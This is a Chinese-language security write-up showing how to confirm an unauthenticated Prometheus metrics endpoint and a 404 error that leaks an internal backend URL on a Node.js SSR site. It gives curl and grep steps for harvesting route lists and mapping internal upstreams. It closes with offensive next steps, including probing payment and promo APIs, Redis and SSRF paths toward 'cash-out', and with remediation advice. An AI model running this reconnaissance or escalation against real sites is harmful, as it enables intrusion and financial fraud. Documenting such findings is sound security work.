# Node.js/SSR 站未授权 Prometheus 指标 + 404 回显内部后端

## 0. 结论

- `GET /__prometheus_metrics` → **200**，约 49~52KB，零认证。
  泄露：`redis_up`、`redis_role{role="master"}`、`nodejs_version_info`、`nodejs_heap_* / eventloop_lag_*`、
  `process_*`、`page_render_time{path="..."}`（按路由聚合，等价于全量路由清单）。
- `GET /api/rest/registration-content/` → **404**，响应体回显
  `"request":"http://127.0.0.1:8080/rest/registration-content/"`，泄露内部 REST 后端地址与代理前缀 `/rest`。
- `robots.txt` 显式 `Disallow /__prometheus_metrics`、`/__prometheus_health` —— 端点本意不对外，实际未做访问控制。

二者组合（指标里的 `path` 标签 + 404 回显的 upstream）即可在零凭据下还原架构：

```
Internet
  └─ HTTPS  https://<TARGET>
        └─ Node.js SSR / BFF（prom-client 指标公开在 /__prometheus_metrics）
              ├─ Redis  instance="main"  role=master
              └─ HTTP   http://127.0.0.1:8080/rest/   ← 内部业务后端（404 回显所泄露）
```

## 1. 前置条件

- 目标公网 HTTPS 可达；
- 执行机若配置了系统代理，本条必须在直连下判断（`curl --noproxy '*'`），否则代理的 502/截断会污染判定；
- 无需任何账号、Cookie、Authorization。

## 2. 复现步骤

### 2.1 一发定性（指标未鉴权）

```bash
curl -sS -m 25 -o /dev/null -w '%{http_code} %{size_download}\n' \
  https://<TARGET>/__prometheus_metrics
# 期望：200 4xxxx
```

### 2.2 取全量并提炼

```bash
curl -sS -m 30 https://<TARGET>/__prometheus_metrics -o prom.txt
wc -c prom.txt

# 指标族（Go/Node 混合时会同时出现两套）
grep -E '^(redis_|nodejs_version_info|process_start_time|page_render|http_)' prom.txt | head -50

# 全量路由清单（最重要的产出）
grep -o 'path="[^"]*"' prom.txt | sort -u

# Redis 角色 / 可用性
grep -E 'redis_role|redis_up' prom.txt

# 运行时指纹
grep -E 'nodejs_version_info|version_info' prom.txt | head
```

实测样例（节选）：

```
# HELP redis_up Redis is available and responding (1 = yes, 0 = no)
redis_up{instance="main"} 1
# HELP redis_role The role of the current connection to Redis (1 = master, 0 = slave/replica, -1 = unknown/error)
redis_role{instance="main",role="master"} 1
nodejs_version_info{version="v20.x"} 1
page_render_time{path="/api/rest/translations/:locale"} 10
page_render_time{path="/api/rest/games"} 15
```

路由清单样例（节选，`path` 标签去重后）：

```
/
/__prometheus_health
/api/front-settings/public
/api/rest/**
/api/rest/games
/api/rest/games/get-cached-games
/api/rest/promo/code/activities/use-encrypted
/api/rest/static-info
/api/rest/translations/:locale
/api/rest/translations/cash/:locale
/apt-pay-form/
/how-it-works
/promocode
/promotions
/signup
```

> 说明：`page_render_time` 的 `path` 标签是「实际被请求过」的路由集合，等同于免费的接口字典。
> 其中带 cash / pay-form / promo / games 的条目就是后续资金面测试的优先入口。

### 2.3 探同族端点与自证

```bash
for p in /__prometheus_health /__prometheus_metrics/ /metrics /__health; do
  printf '%-26s ' "$p"
  curl -sS -m 10 -o /dev/null -w '%{http_code} %{size_download}\n' "https://<TARGET>$p"
done

curl -sS https://<TARGET>/robots.txt | grep -i -E 'prometheus|metrics|admin|internal'
```

### 2.4 触发错误回显（泄露内部后端）

```bash
curl -sS -m 15 https://<TARGET>/api/rest/registration-content/
```

实测响应：

```json
{"status":404,"statusText":"Not Found","statusMessage":"Not Found",
 "request":"http://127.0.0.1:8080/rest/registration-content/",
 "response":{"_data":""},"data":""}
```

字段含义：
- `request` = 上游真实请求 URL（**内网后端 + 端口 + 路径前缀**）；
- `response` = 上游响应体包装（`_data` 为空说明 404 无 body）。

### 2.5 批量化收集不同 upstream

从 2.2 的路由清单里，把每条路由改写成「不存在但同前缀」的路径，观察 `request` 字段是否指向不同 host/port/前缀：

```bash
for p in games static-info translations/locale promo/code/activities/use-encrypted; do
  curl -sS -m 10 "https://<TARGET>/api/rest/${p}-nonexistent-zz" \
   | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d.get("request"))' 2>/dev/null
done
```

命中后得到的是「公网前缀 → 内部 upstream」的映射表，可用于：
- 判断后端是否只监听 127.0.0.1（只能经 SSRF/前端代理到达）；
- 若前端存在任意 URL 代理/图片代理，把该 upstream 作为内网探测起点。

## 3. 判据

| 检查 | 命中特征 |
|---|---|
| 指标端点 | 200，`text/plain`，含 `redis_*` / `nodejs_*` / `process_*` / `page_render_time` |
| 路由泄露 | `grep -o 'path="[^"]*"'` 输出数量可观（>5）且含业务路径 |
| 内部后端 | 404 包装里 `request` 字段为 `http://127.0.0.1:<port>/...` 或内网主机名 |
| 自证 | robots.txt 里 Disallow 了 `/__prometheus*` 之类的路径 |

## 4. 失败原因排查

1. **401/403** —— 指标端点有 Basic Auth 或 IP 白名单。换出口 IP；或改试 `/metrics`、`/__health`、`/internal/metrics`、`/api/metrics`。
2. **404** —— 路由名不同。Next/Nuxt 常见 `/api/metrics`、`/_next/...`；用前端 JS chunk 与 robots.txt 里的字符串反查 `prometheus` / `metrics`。
3. **代理污染** —— 走系统代理时出现 5xx/空 body/异常小体积，加 `--noproxy '*'` 复测。
4. **软 200** —— SPA rewrite 会把任意不存在的路径也返回 200（HTML）。先对随机路径取基线，比较 Content-Type 与结构，别把软 200 当命中。
5. **指标里标签很多但无路由** —— 说明该指标未按 path 打标签（无 `page_render_time`）；此时退化为「运行时指纹 + Redis 状态」的低价值泄露，转向其他信息面。

## 5. 情报价值 / 下一步

- `redis_role=master` + `instance=main` ⇒ 后端直连主库，写路径可能就是业务主库，值得继续找 Redis 未授权/弱口令/命令注入类面。
- 路由清单里出现支付/促销/兑换类接口（cash、pay-form、promo code、games）时，优先做未授权访问、参数篡改、签名校验缺失测试。
- 404 回显的 `127.0.0.1:8080` 说明前端与后端同机部署；若前端有其他代理能力，可据此做内网面横向。
- 本条只达到 info-leak（侦察面），单独不构成资金损失；需与上述业务接口结合才可能推进到出金。

## 6. 防护建议（给客户）

1. 指标端点从公网路由中移除，或加认证 + IP 允许列表；
2. 统一错误响应禁止回显 upstream 绝对 URL（只返回 trace_id）；
3. `page_render_time` 的 path 标签做基数控制与脱敏，避免变成接口清单。
